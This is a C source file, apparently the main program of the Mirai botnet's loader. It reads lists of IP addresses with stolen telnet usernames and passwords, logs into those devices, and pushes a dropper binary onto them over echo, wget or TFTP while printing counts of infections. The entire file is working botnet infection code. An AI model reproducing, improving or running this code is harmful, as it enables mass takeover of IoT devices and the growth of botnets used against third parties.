#define _GNU_SOURCE

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <string.h>
#include <pthread.h>
#include <sys/socket.h>
#include <arpa/inet.h>
#include <errno.h>
#include <ctype.h>
#include "headers/includes.h"
#include "headers/server.h"
#include "headers/telnet_info.h"
#include "headers/binary.h"
#include "headers/util.h"

static void *stats_thread(void *);

static struct server *srv;
static volatile int stats_running = TRUE;

char *id_tag = "telnet";

static BOOL valid_id_tag(const char *tag)
{
    size_t i, len;

    if (tag == NULL)
        return FALSE;
    len = strlen(tag);
    if (len == 0 || len > 31)
        return FALSE;
    for (i = 0; i < len; i++)
    {
        unsigned char c = (unsigned char)tag[i];
        if (!isalnum(c) && c != '.' && c != '_' && c != '-')
            return FALSE;
    }
    return TRUE;
}

static BOOL valid_ipv4(const char *value, ipv4_t *out)
{
    struct in_addr addr;

    if (value == NULL || inet_pton(AF_INET, value, &addr) != 1)
        return FALSE;
    *out = addr.s_addr;
    return TRUE;
}

int main(int argc, char **args)
{
    pthread_t stats_thrd;
    ipv4_t *addrs;
    ipv4_t parsed;
    uint32_t max_open;
    unsigned int workers;
    long cpus;
    uint32_t total = 0;
    struct telnet_info info;
    char strbuf[1024];

    if (argc > 2)
    {
        fprintf(stderr, "Usage: %s [id_tag]\n", args[0]);
        return 1;
    }
    if (argc == 2)
    {
        if (!valid_id_tag(args[1]))
        {
            fprintf(stderr, "Invalid id_tag (use 1-31 characters from [A-Za-z0-9._-])\n");
            return 1;
        }
        id_tag = args[1];
    }

    if (!valid_ipv4(MIRAI_LOADER_BIND_ADDR, &parsed))
    {
        fprintf(stderr, "MIRAI_LOADER_BIND_ADDR must be an IPv4 literal\n");
        return 1;
    }
    addrs = malloc(sizeof(*addrs));
    if (addrs == NULL)
    {
        fprintf(stderr, "Out of memory allocating bind address\n");
        return 1;
    }
    addrs[0] = parsed;

    if (!valid_ipv4(MIRAI_LOADER_ADDR, &parsed))
    {
        fprintf(stderr, "MIRAI_LOADER_ADDR must be an IPv4 literal\n");
        free(addrs);
        return 1;
    }
    if (!valid_ipv4(MIRAI_LOADER_TFTP_ADDR, &parsed))
    {
        fprintf(stderr, "MIRAI_LOADER_TFTP_ADDR must be an IPv4 literal\n");
        free(addrs);
        return 1;
    }

    max_open = (uint32_t)MIRAI_LOADER_MAX_OPEN;
    if (max_open < 1 || max_open > MIRAI_LOADER_MAX_OPEN_CAP)
    {
        fprintf(stderr, "MIRAI_LOADER_MAX_OPEN is out of range\n");
        free(addrs);
        return 1;
    }

    cpus = sysconf(_SC_NPROCESSORS_ONLN);
    if (cpus < 1)
        cpus = 1;
    workers = (unsigned int)MIRAI_LOADER_WORKERS;
    if (workers == 0)
        workers = (unsigned int)cpus;
    if (workers < 1)
        workers = 1;
    if (workers > MIRAI_LOADER_MAX_WORKERS)
        workers = MIRAI_LOADER_MAX_WORKERS;

    if (!binary_init())
    {
        fprintf(stderr, "Failed to load bins/dlr.* as dropper\n");
        free(addrs);
        return 1;
    }

    srv = server_create((uint8_t)workers, 1, addrs, max_open,
                        MIRAI_LOADER_ADDR, (port_t)MIRAI_LOADER_PORT, MIRAI_LOADER_TFTP_ADDR);
    if (srv == NULL)
    {
        fprintf(stderr, "Failed to initialize server. Aborting\n");
        return 1;
    }

    if (pthread_create(&stats_thrd, NULL, stats_thread, NULL) != 0)
    {
        fprintf(stderr, "Failed to start stats thread\n");
        server_destroy(srv);
        return 1;
    }

    while (stats_running && fgets(strbuf, sizeof(strbuf), stdin) != NULL)
    {
        size_t len = strlen(strbuf);
        char *line;

        if (len == sizeof(strbuf) - 1 && strbuf[len - 1] != '\n')
        {
            int ch;

            while ((ch = getchar()) != '\n' && ch != EOF)
                ;
            fprintf(stderr, "Discarding overlong input line (limit %zu bytes)\n", sizeof(strbuf) - 2);
            ATOMIC_INC(&srv->total_input);
            continue;
        }

        line = util_trim(strbuf);
        if (line == NULL || *line == '\0')
        {
            usleep(10000);
            continue;
        }

        memset(&info, 0, sizeof(info));
        if (telnet_info_parse(line, &info) == NULL)
            fprintf(stderr, "Failed to parse telnet info (format: ip:port user:pass arch): %s\n", line);
        else
        {
            server_queue_telnet(srv, &info);
            if (total++ % 1000 == 0)
                usleep(100000);
        }

        ATOMIC_INC(&srv->total_input);
    }

    printf("Hit end of input.\n");
    fflush(stdout);

    while (ATOMIC_GET(&srv->curr_open) > 0)
        sleep(1);

    stats_running = FALSE;
    pthread_join(stats_thrd, NULL);
    server_destroy(srv);
    srv = NULL;
    return 0;
}

static void *stats_thread(void *arg)
{
#ifndef DEBUG
    uint32_t seconds = 0;
#endif

    (void)arg;
    while (stats_running)
    {
#ifndef DEBUG
        printf("%us\tProcessed: %u\tConns: %u\tLogins: %u\tRan: %u\tEchoes:%u Wgets: %u, TFTPs: %u\n",
               seconds++, (unsigned int)ATOMIC_GET(&srv->total_input),
               (unsigned int)ATOMIC_GET(&srv->curr_open),
               (unsigned int)ATOMIC_GET(&srv->total_logins),
               (unsigned int)ATOMIC_GET(&srv->total_successes),
               (unsigned int)ATOMIC_GET(&srv->total_echoes),
               (unsigned int)ATOMIC_GET(&srv->total_wgets),
               (unsigned int)ATOMIC_GET(&srv->total_tftps));
#endif
        fflush(stdout);
        sleep(1);
    }
    return NULL;
}
